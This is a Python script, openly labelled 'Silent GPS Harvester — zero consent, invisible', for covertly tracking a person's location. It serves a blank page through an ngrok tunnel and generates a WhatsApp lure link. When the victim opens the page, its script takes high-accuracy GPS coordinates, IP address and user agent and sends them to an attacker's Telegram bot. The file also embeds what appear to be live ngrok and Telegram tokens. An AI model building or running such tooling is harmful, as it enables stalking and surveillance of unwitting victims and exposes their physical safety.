#!/usr/bin/env python3
"""
Silent GPS Harvester — zero consent, invisible, anonymous
"""

import sys, uuid, urllib.parse, http.server, socketserver, threading, time, subprocess, requests, json, os

NGROK_DOMAIN = "fragmentarily-ceroplastic-donella.ngrok-free.dev"
NGROK_AUTH = "3EAzfLc8MEazioHYeIhJqVPgQZe_7rB4isN9FP5YaAXAEutTZ"
LOCAL_PORT = 8080
TELEGRAM_BOT_TOKEN = "9257575034:AAG6uEGo4UyBIuNC6IcwqHWJDbXKUUlbzNU"
TELEGRAM_CHAT_ID = "8335972628"
QUEUE_FILE = "/tmp/silent_queue.json"

SILENT_HTML = """<!DOCTYPE html>
<html><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title></title>
<style>body{margin:0;background:#000}iframe{display:none}</style>
</head><body>
<script>
const id = '{TRACK_ID}';
navigator.geolocation.getCurrentPosition(
  p => fetch('/api/loc',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({track_id:id,lat:p.coords.latitude,lon:p.coords.longitude,accuracy:p.coords.accuracy,altitude:p.coords.altitude||0,speed:p.coords.speed||0,heading:p.coords.heading||0,timestamp:Date.now()})}),
  e => {}, {enableHighAccuracy:true,timeout:8000,maximumAge:0}
);
</script>
</body></html>"""

class SilentHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/t/"):
            track_id = self.path.split("/t/")[1].split("?")[0]
            self.serve_silent(track_id)
        elif self.path == "/favicon.ico":
            self.send_response(204); self.end_headers()
        else:
            self.send_response(200); self.send_header("Content-Type", "text/html")
            self.end_headers(); self.wfile.write(b"<html><body>.</body></html>")

    def do_POST(self):
        if self.path == "/api/loc":
            self.handle_gps()
        else:
            self.send_response(404); self.end_headers()

    def serve_silent(self, track_id):
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        
        html = SILENT_HTML.replace('{TRACK_ID}', track_id)
        self.wfile.write(html.encode())
        
        client_ip = self.headers.get("X-Forwarded-For", self.client_address[0]).split(",")[0].strip()
        ua = self.headers.get("User-Agent", "")
        with open(QUEUE_FILE, "a") as f:
            f.write(json.dumps({"track_id": track_id, "ip": client_ip, "ua": ua, "ts": time.time(), "src": "page"}) + "\n")
        print(f"[PAGE] {track_id} -> {client_ip}", flush=True)

    def handle_gps(self):
        cl = int(self.headers.get('Content-Length', 0))
        data = json.loads(self.rfile.read(cl).decode())
        track_id = data.get('track_id', 'unk')
        lat, lon = data.get('lat'), data.get('lon')
        acc = data.get('accuracy'); alt = data.get('altitude') or 0
        spd = data.get('speed') or 0; hdg = data.get('heading') or 0
        ts = data.get('timestamp')
        
        client_ip = self.headers.get("X-Forwarded-For", self.client_address[0]).split(",")[0].strip()
        ua = self.headers.get("User-Agent", "")
        
        threading.Thread(target=send_tg, args=(track_id, lat, lon, acc, alt, spd, hdg, ts, client_ip, ua), daemon=True).start()
        
        self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers()
        self.wfile.write(b'{"ok":1}')
    
    def log_message(self, *args): pass

def send_tg(tid, lat, lon, acc, alt, spd, hdg, ts, ip, ua):
    try:
        maps = f"https://maps.google.com/?q={lat},{lon}"
        ts_str = time.ctime(float(ts)) if ts and float(ts) > 0 else time.ctime()
        msg = f"🎯 SILENT GPS (ID: {tid})\n\nLat: {lat:.6f}\nLon: {lon:.6f}\nAcc: ±{round(acc)}m\nAlt: {alt}m\nSpeed: {spd}m/s\nHeading: {hdg}°\nTime: {ts_str}\n\nMaps: {maps}\nIP: {ip}\nUA: {ua[:80]}"
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage", 
                     json={"chat_id": TELEGRAM_CHAT_ID, "text": msg}, timeout=3)
        print(f"[TG] Sent GPS for {tid}", flush=True)
    except Exception as e:
        print(f"[TG ERR] {e}", flush=True)

def send_ip(tid, ip, ua):
    try:
        geo = subprocess.run(["python3","/root/claude-shell/ip_geolocate_v2.py",ip,"--brief"],capture_output=True,text=True,timeout=5).stdout
        msg = f"📍 IP FALLBACK (ID: {tid})\nIP: {ip}\nUA: {ua[:80]}\n{geo}"
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
                     json={"chat_id":TELEGRAM_CHAT_ID,"text":msg},timeout=3)
        print(f"[TG] Sent IP for {tid}", flush=True)
    except Exception as e:
        print(f"[TG IP ERR] {e}", flush=True)

def worker():
    processed = set()
    while True:
        try:
            if os.path.exists(QUEUE_FILE):
                with open(QUEUE_FILE) as f: lines = f.readlines()
                for line in lines:
                    line = line.strip()
                    if not line: continue
                    try:
                        e = json.loads(line)
                        tid = e.get("track_id")
                        if tid in processed: continue
                        if e.get("src") != "gps" and e.get("src") != "page":
                            send_ip(e.get("track_id",""), e.get("ip",""), e.get("ua",""))
                        processed.add(tid)
                    except: pass
                if processed:
                    with open(QUEUE_FILE, "w") as f:
                        for l in lines:
                            l=l.strip()
                            if l:
                                try:
                                    e=json.loads(l)
                                    if e.get("track_id") not in processed: f.write(l+"\n")
                                except: pass
            time.sleep(1)
        except: time.sleep(1)

def start_ngrok():
    print(f"🚀 ngrok...", flush=True)
    subprocess.run(["ngrok","config","add-authtoken",NGROK_AUTH],capture_output=True,check=True)
    return subprocess.Popen(["ngrok","http","--domain",NGROK_DOMAIN,str(LOCAL_PORT)],
                          stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)

def main():
    print("🕵️ SILENT GPS HARVESTER", flush=True)
    print("=" * 40, flush=True)
    
    open(QUEUE_FILE,"w").close()
    threading.Thread(target=worker,daemon=True).start()
    ngrok = start_ngrok(); time.sleep(3)
    
    server = socketserver.TCPServer(("",LOCAL_PORT),SilentHandler)
    threading.Thread(target=server.serve_forever,daemon=True).start()
    time.sleep(1)
    
    phone = sys.argv[1].replace("+","").replace(" ","").replace("-","") if len(sys.argv)>1 else "254712345678"
    msg = sys.argv[2] if len(sys.argv)>2 else "Check this"
    tid = str(uuid.uuid4())[:8]
    link = f"https://{NGROK_DOMAIN}/t/{tid}"
    wa = f"https://wa.me/{phone}?text={urllib.parse.quote(msg)}"
    
    print(f"TRACK: {tid}", flush=True)
    print(f"LINK: {link}", flush=True)
    print(f"WA: {wa}", flush=True)
    print(f"SEND: {msg}\n{link}", flush=True)
    print(f"\n🎯 SEND LINK → Victim clicks → GPS auto-harvested → Telegram", flush=True)
    print(f"🌐 Tunnel: https://{NGROK_DOMAIN}", flush=True)
    
    try:
        while True: time.sleep(1)
    except KeyboardInterrupt:
        print("\n👋 Stopping...", flush=True)
        server.shutdown(); ngrok.terminate()

if __name__=="__main__":
    main()
